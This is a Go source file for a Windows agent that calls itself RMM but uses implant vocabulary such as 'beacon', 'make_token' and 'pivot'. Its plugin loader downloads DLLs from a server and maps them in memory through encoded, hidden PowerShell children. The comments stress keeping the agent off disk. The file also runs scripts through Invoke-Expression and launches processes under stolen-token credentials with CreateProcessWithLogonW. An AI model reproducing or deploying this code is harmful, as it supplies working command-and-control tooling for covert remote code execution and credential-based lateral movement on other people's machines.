//go:build windows

package main

import (
	"bytes"
	"context"
	"errors"
	"fmt"
	"io"
	"net/http"
	"os"
	"os/exec"
	"runtime"
	"strings"
	"syscall"
	"time"
	"unsafe"
)

// loadPluginPEPowershellHost executes a plugin from a memory-hosted session
// while keeping the sacrificial child process the plugin model requires.
// Instead of re-executing this agent's image (inside a loader host that path
// names powershell.exe), a bounded Windows PowerShell child hosts the
// identical --plugin-child contract: the DLL bytes travel the standard
// length-prefixed stdin frame, the child maps them in memory with an
// Add-Type compiled C# mapper, and the export result returns over stdout.
// Nothing is written to disk — no agent image, no plugin file — exactly like
// the copy-of-self plugin child. A bad plugin crashes only the child, never
// the agent or its host. The child launches through the same
// runPluginCommand identity path as every other plugin child. Plugins that
// opt into the Windows loader (RMMRequiresWindowsLoader) are staged to a
// temporary file and loaded through a --plugin-library-child PowerShell
// child so that CRT initialization and TLS callbacks run correctly; the
// staged file is removed after the child exits, keeping the agent image
// off disk.
func loadPluginPEPowershellHost(client *http.Client, cfg *config, url, exportName, input string) (string, error) {
	ctx, cancel := context.WithTimeout(agentContext, pluginRunTimeout)
	defer cancel()
	return loadPluginPEPowershellHostContext(ctx, client, cfg, url, exportName, input)
}

// loadPluginPEPowershellHostContext is the context-aware form used by both
// one-shot and long-lived channel plugins from a memory-hosted session.
// The caller owns cancellation so a persistent pivot child cannot outlive
// the beacon process during shutdown — the same contract as
// loadPluginPEContext for on-disk sessions.
func loadPluginPEPowershellHostContext(ctx context.Context, client *http.Client, cfg *config, url, exportName, input string) (result string, resultErr error) {
	if runtime.GOARCH != "amd64" {
		return "", errors.New("PE plugins require the windows/amd64 agent build")
	}
	data, err := requestContext(ctx, client, cfg, http.MethodGet, url, values(cfg), nil)
	if err != nil {
		return "", fmt.Errorf("plugin download failed: %w", err)
	}
	if len(data) == 0 || len(data) > 512*1024*1024 || len(input) > 4096 || !pluginExportPattern.MatchString(exportName) {
		return "", errors.New("invalid plugin size, input size, or export name")
	}
	useWindowsLoader, err := pluginRequiresWindowsLoader(data)
	if err != nil {
		return "", err
	}
	if useWindowsLoader {
		// The plugin requires CRT/TLS initialization that the C# manual
		// mapper cannot provide. Stage the DLL to a temporary file and
		// load it through the Windows loader in a PowerShell child, then
		// clean up. Only the transient plugin file touches disk — the
		// agent image stays in memory.
		return loadPluginPEPowershellLibraryHost(ctx, data, exportName, input)
	}
	executable, err := windowsPowerShellExecutable()
	if err != nil {
		return "", err
	}
	script := pluginPowershellHostScript(exportName)
	cmd := newBoundedCommand(ctx, executable,
		"-NoLogo", "-NoProfile", "-NonInteractive", "-EncodedCommand", winrmEncodedCommand(script))
	cmd.Stdin = framePluginForChild(data, input)
	var stdout, stderr bytes.Buffer
	cmd.WaitDelay = 2 * time.Second
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr
	if err := runPluginCommand(cmd); err != nil {
		if errors.Is(err, errPluginNeedsLogon) {
			creds, _ := logonCredsFromError(err)
			args := pluginLogonPowerShellArgs(executable)
			return runPluginWithLogonW(ctx, args, cmd.Stdin, &creds, "RMM_PLUGIN_HOST_SCRIPT="+script)
		}
		if errors.Is(ctx.Err(), context.DeadlineExceeded) {
			return "", fmt.Errorf("plugin timed out after %s", pluginRunTimeout)
		}
		if ctx.Err() != nil {
			return "", ctx.Err()
		}
		message := strings.TrimSpace(stderr.String())
		if message == "" {
			message = err.Error()
		}
		return "", fmt.Errorf("plugin child failed: %s", message)
	}
	return strings.TrimRight(stdout.String(), "\x00\r\n"), nil
}

// loadPluginPEPowershellLibraryHost stages a Windows-loader plugin to a
// temporary file and runs it through a PowerShell child that calls
// LoadLibraryExW. This path exists for in-memory sessions that need to
// execute plugins requiring CRT initialization or TLS callbacks (such as
// document-embeddings-autonomous.dll with its statically linked ONNX
// Runtime). The temporary file is protected by the same DACL as the
// on-disk plugin staging path and is removed after the child exits.
func loadPluginPEPowershellLibraryHost(ctx context.Context, data []byte, exportName, input string) (result string, resultErr error) {
	path, cleanup, err := stageWindowsPlugin(data)
	if err != nil {
		return "", fmt.Errorf("stage plugin for in-memory library host: %w", err)
	}
	defer func() { resultErr = errors.Join(resultErr, cleanup()) }()
	executable, err := windowsPowerShellExecutable()
	if err != nil {
		return "", err
	}
	script := pluginPowershellLibraryHostScript(exportName, path)
	cmd := newBoundedCommand(ctx, executable,
		"-NoLogo", "-NoProfile", "-NonInteractive", "-EncodedCommand", winrmEncodedCommand(script))
	cmd.Stdin = strings.NewReader(input)
	var stdout, stderr bytes.Buffer
	cmd.WaitDelay = 2 * time.Second
	cmd.Stdout = &stdout
	cmd.Stderr = &stderr
	if err := runPluginCommand(cmd); err != nil {
		if errors.Is(err, errPluginNeedsLogon) {
			// The child will run as the make_token identity which may lack
			// read access to the staged DLL. Grant explicit read permission.
			creds, _ := logonCredsFromError(err)
			identity := creds.user
			if creds.domain != "" {
				identity = creds.domain + `\` + creds.user
			}
			if icaclsErr := exec.Command("icacls", path, "/grant", identity+":R").Run(); icaclsErr != nil {
				return "", fmt.Errorf("grant plugin read access to %s: %w", identity, icaclsErr)
			}
			args := pluginLogonPowerShellArgs(executable)
			return runPluginWithLogonW(ctx, args, strings.NewReader(input), &creds, "RMM_PLUGIN_HOST_SCRIPT="+script)
		}
		if errors.Is(ctx.Err(), context.DeadlineExceeded) {
			return "", fmt.Errorf("plugin timed out after %s", pluginRunTimeout)
		}
		if ctx.Err() != nil {
			return "", ctx.Err()
		}
		message := strings.TrimSpace(stderr.String())
		if message == "" {
			message = err.Error()
		}
		return "", fmt.Errorf("plugin child failed: %s", message)
	}
	// Best-effort cleanup of the staged file once the child has exited and
	// released its handle. The deferred cleanup() already handles this, but
	// an eager removal shortens the window.
	_ = os.Remove(path)
	return strings.TrimRight(stdout.String(), "\x00\r\n"), nil
}

// procWriteFileK writes stdin data to the plugin child's pipe handle.
var procWriteFileK = spawnasKernel32.NewProc("WriteFile")

// createInheritableReadPipe creates a pipe where the read end is inheritable
// (for a child process's stdin) and the write end stays with the parent.
func createInheritableReadPipe() (readH, writeH syscall.Handle, err error) {
	sa := struct {
		nLength              uint32
		lpSecurityDescriptor uintptr
		bInheritHandle       int32
	}{bInheritHandle: 1}
	sa.nLength = uint32(unsafe.Sizeof(sa))
	r, _, callErr := procCreatePipeK.Call(
		uintptr(unsafe.Pointer(&readH)),
		uintptr(unsafe.Pointer(&writeH)),
		uintptr(unsafe.Pointer(&sa)),
		0,
	)
	if r == 0 {
		return 0, 0, fmt.Errorf("CreatePipe: %w", callErr)
	}
	// Make the write end non-inheritable so only the parent writes.
	if ok, _, callErr := procSetHandleInfo.Call(uintptr(writeH), handleFlagInherit, 0); ok == 0 {
		procCloseHandleK.Call(uintptr(readH))
		procCloseHandleK.Call(uintptr(writeH))
		return 0, 0, fmt.Errorf("SetHandleInformation: %w", callErr)
	}
	return readH, writeH, nil
}

// pluginLogonPowerShellArgs keeps the fallback command below the Windows
// logon API's command-line limit; the script is supplied in the environment.
func pluginLogonPowerShellArgs(executable string) []string {
	return []string{executable, "-NoLogo", "-NoProfile", "-NonInteractive", "-Command", "$s=$env:RMM_PLUGIN_HOST_SCRIPT; Remove-Item Env:RMM_PLUGIN_HOST_SCRIPT; Invoke-Expression $s"}
}

// runPluginWithLogonW runs a plugin child under make_token credentials using
// CreateProcessWithLogonW.  When *captured* carries a non-empty user the
// credentials are used directly — this is the TOCTOU-safe path where the
// caller verified the identity and snapshotted the credentials atomically.
// A nil or zero-value *captured* falls back to reading the global
// spawnCredentials (acceptable only for call-sites that cannot race, e.g.
// the PowerShell host's own fallback where the caller already holds the
// token under the same lock scope).
//
// The child uses LOGON_NETCREDENTIALS_ONLY (type-9 logon) to preserve the
// original make_token semantics: the local identity is the agent's process
// account, and the network identity is the alternate credentials.
func runPluginWithLogonW(ctx context.Context, args []string, stdin io.Reader, captured *winrmCredentials, extraEnv ...string) (string, error) {
	var creds winrmCredentials
	if captured != nil && captured.user != "" {
		creds = *captured
	} else {
		tokenMu.Lock()
		creds = spawnCredentials
		tokenMu.Unlock()
	}
	if creds.user == "" {
		return "", errors.New("no stored credentials for plugin logon fallback")
	}

	userPtr, domainPtr, passwordPtr, err := logonCredentialPointers(creds.user, creds.domain, creds.password)
	if err != nil {
		return "", err
	}
	if len(args) == 0 {
		return "", errors.New("plugin logon fallback requires a command")
	}
	execPtr, err := syscall.UTF16PtrFromString(args[0])
	if err != nil {
		return "", fmt.Errorf("encode executable: %w", err)
	}
	cmdLine, err := syscall.UTF16PtrFromString(buildWindowsCmdLine(args))
	if err != nil {
		return "", fmt.Errorf("encode command line: %w", err)
	}

	// Stdin pipe: read end inheritable (child reads), write end non-inheritable.
	stdinReadH, stdinWriteH, err := createInheritableReadPipe()
	if err != nil {
		return "", fmt.Errorf("plugin logon stdin pipe: %w", err)
	}

	// Stdout+stderr pipe: write end inheritable (child writes), read end non-inheritable.
	stdoutReadH, stdoutWriteH, err := createInheritablePipe()
	if err != nil {
		procCloseHandleK.Call(uintptr(stdinReadH))
		procCloseHandleK.Call(uintptr(stdinWriteH))
		return "", fmt.Errorf("plugin logon stdout pipe: %w", err)
	}
	defer procCloseHandleK.Call(uintptr(stdoutReadH))

	si := spawnasStartupInfoW{
		Cb:        uint32(unsafe.Sizeof(spawnasStartupInfoW{})),
		Flags:     startfUseStdHandles,
		StdInput:  stdinReadH,
		StdOutput: stdoutWriteH,
		StdError:  stdoutWriteH,
	}
	var pi spawnasProcessInformation
	env := os.Environ()
	if len(extraEnv) != 0 {
		// Replace inherited entries so the child sees exactly the supplied script.
		filtered := env[:0]
		for _, entry := range env {
			if !strings.HasPrefix(strings.ToUpper(entry), "RMM_PLUGIN_HOST_SCRIPT=") {
				filtered = append(filtered, entry)
			}
		}
		env = append(filtered, extraEnv...)
	}
	envBlock := buildEnvBlock(env)
	flags := uint32(createUnicodeEnv | normalPriorityClassFlag)

	r, _, callErr := procCreateProcessWithLogonW.Call(
		uintptr(unsafe.Pointer(userPtr)),
		uintptr(unsafe.Pointer(domainPtr)),
		uintptr(unsafe.Pointer(passwordPtr)),
		logonNetcredentialsOnly,
		uintptr(unsafe.Pointer(execPtr)),
		uintptr(unsafe.Pointer(cmdLine)),
		uintptr(flags),
		uintptr(unsafe.Pointer(&envBlock[0])),
		0,
		uintptr(unsafe.Pointer(&si)),
		uintptr(unsafe.Pointer(&pi)),
	)
	// Close child-side pipe ends; the child inherited copies at creation.
	procCloseHandleK.Call(uintptr(stdinReadH))
	procCloseHandleK.Call(uintptr(stdoutWriteH))
	if r == 0 {
		procCloseHandleK.Call(uintptr(stdinWriteH))
		return "", fmt.Errorf("plugin logon fallback: CreateProcessWithLogonW: %w", callErr)
	}
	defer procCloseHandleK.Call(uintptr(pi.Process))
	defer procCloseHandleK.Call(uintptr(pi.Thread))

	// Feed stdin in a goroutine to avoid deadlock when the child's stdout
	// buffer fills before all stdin data has been consumed.
	go func() {
		defer procCloseHandleK.Call(uintptr(stdinWriteH))
		buf := make([]byte, 65536)
		for {
			n, readErr := stdin.Read(buf)
			if n > 0 {
				var written uint32
				ok, _, _ := procWriteFileK.Call(
					uintptr(stdinWriteH),
					uintptr(unsafe.Pointer(&buf[0])),
					uintptr(n),
					uintptr(unsafe.Pointer(&written)), 0)
				if ok == 0 {
					return
				}
			}
			if readErr != nil {
				return
			}
		}
	}()

	out, err := collectRunasOutput(ctx, pi.Process, stdoutReadH)
	if err != nil {
		if state, _, _ := procWaitSingleObject.Call(uintptr(pi.Process), 0); state == 258 {
			procTerminateProcess.Call(uintptr(pi.Process), 1)
			procWaitSingleObject.Call(uintptr(pi.Process), 5000)
		}
	}
	return strings.TrimRight(out, "\x00\r\n"), err
}
